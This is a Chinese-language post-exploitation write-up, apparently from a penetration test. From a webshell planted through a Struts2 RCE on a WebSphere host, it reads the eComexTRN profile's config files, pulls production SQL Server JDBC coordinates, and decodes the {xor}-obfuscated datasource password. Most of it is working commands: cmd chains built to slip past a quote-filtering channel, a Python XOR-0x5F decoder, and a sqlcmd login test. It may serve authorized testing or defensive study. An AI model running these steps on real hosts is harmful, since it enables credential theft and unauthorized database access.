# eComexTRN（WebSphere profile）部署配置暴露生产 SQL Server JDBC 坐标与 {xor} 数据源口令

## 适用面 / 前置条件
- 已在部署 eComexWEB 的 Windows + WebSphere 应用主机上获得任意命令执行或任意文件读（本例：eComexWEB Struts2 RCE 落地的 JSP WebShell，身份为域服务账号，低权即可）。
- 同机存在独立的 WebSphere profile（本例 eComexTRN，承载交易适配层 TrxAdapter / Transaccional EAR），其 `installedApps` 与 `config` 目录对该账号可读（同账号安装，默认继承读权限）。
- 全程只读：`dir` / `findstr` / `more`，不写文件、不重启服务、不连接数据库。
- **通道限制**：若命令执行通道按 cmd 拼接且不转义，禁止命令中出现反斜杠与引号。用 `cd .. & cd <DIR>` 链式切换（cmd 下 & 无需转义），用 `findstr /i <key> <file>` 取值，不要用带引号的 `type`。

## 步骤

### 1) 确认 profile 与已部署应用
```
cd .. & cd eComexTRN & cd installedApps & cd <CELL_NODE> & dir /b
```
期望：出现交易适配层 EAR（形如 `<Biz>Transaccional.ear`）。据此锁定真正触库的应用，别读错 profile（eComexTRN ≠ eComexWEB）。

### 2) 读 WAR 的 META-INF/context.xml，取 JDBC 坐标
```
cd .. & cd <Biz>Transaccional.ear & cd <app>-trunk.war & cd META-INF & findstr /i password context.xml & findstr /i username context.xml & findstr /i url context.xml
```
判据：出现
```
<Resource name="jdbc/<DS_NAME>" ... />
url="jdbc:jtds:sqlserver://<DB_HOST>:1433/<DB_NAME>"
username="<DB_USER>"
password="<REDACTED 或占位>"
```
`jdbc:jtds:sqlserver://` 前缀 = SQL Server；存在 username/password 字段说明不是纯集成认证。注意：WAR 里的 password 可能是部署前模板（空/占位/极短值），**运行值在 WebSphere 节点资源文件里**。

### 3) 读 WebSphere 节点资源文件，取同一数据源的真实口令（{xor}）
```
cd .. & cd eComexTRN & cd config & cd cells & cd <CELL_NAME> & cd nodes & cd <NODE_NAME> & cd servers & cd server1
findstr /i databaseName resources.xml
findstr /i xor resources.xml
```
判据：同一 datasource 上出现
```
<resourceProperties xmi:id="..." name="password" type="java.lang.String" value="{xor}<B64>" required="false"/>
<resourceProperties ... name="databaseName" ... value="<DB_NAME>"/>
```
必须核对 context.xml 的 JNDI 名与该 datasource 的 jndiName 一致，才可断言「同一口令即生产库口令」。

### 4) 离线解码 {xor}（WebSphere 专有可逆混淆，不是哈希）
```
python3 - <<'EOF'
import base64
def ws_xor(v):
    if v.startswith("{xor}"): v = v[5:]
    return bytes(b ^ 0x5F for b in base64.b64decode(v)).decode('latin1')
print(ws_xor("<VALUE_FROM_resources.xml>"))
EOF
```
判据：输出全为可打印 ASCII、长度合理 → 即数据源口令明文。
失败排查：漏去掉 `{xor}` 前缀 / XOR 键不是 `0x5F` / base64 串被截断或含换行。

## 后续（本条未做，需另行授权）
从落地主机或可达该网段的跳板，用 `<DB_USER>` + 解码口令连 `<DB_HOST>:1433`，先只读判权：
```
sqlcmd -S <DB_HOST>,1433 -U <DB_USER> -P '<PASS>' -l 10 -y 0 -Q "SELECT @@version;"
```
只有登录成功才算「生产库凭据可用」。TDS 端口可能只内网可达，连不上不代表凭据无效。

## 证伪条件（降级为「配置文件暴露」）
1. context.xml 的 `jdbc/<DS_NAME>` 与 resources.xml 中 `databaseName` 对应项不是同一 JNDI 数据源；
2. 该 DB 账号在生产 SQL Server 登录返回 18456。
命中任一 ⇒ 仍属敏感信息泄露，但不构成有效的生产 DB 凭据。

## 常见失败原因
- 通道不支持反斜杠/引号 → 命令被截断或 500；改用 `cd .. & cd <DIR>` 链 + `findstr`，不要 `type "..."`。
- 只读了 WAR 模板就下结论（password 为空/占位）→ 运行值在 WebSphere `config/.../resources.xml`。
- 多 profile 混读（eComexWEB 与 eComexTRN 各有一套 config），读错 profile 会拿到无关数据源。
- `jtds` 连接串里的 DB 主机名对公网/当前主机不可达是正常现象，不等于凭据无效。
- 把 `{xor}` 当哈希去跑 hashcat —— 它是混淆，本地一行代码即可还原。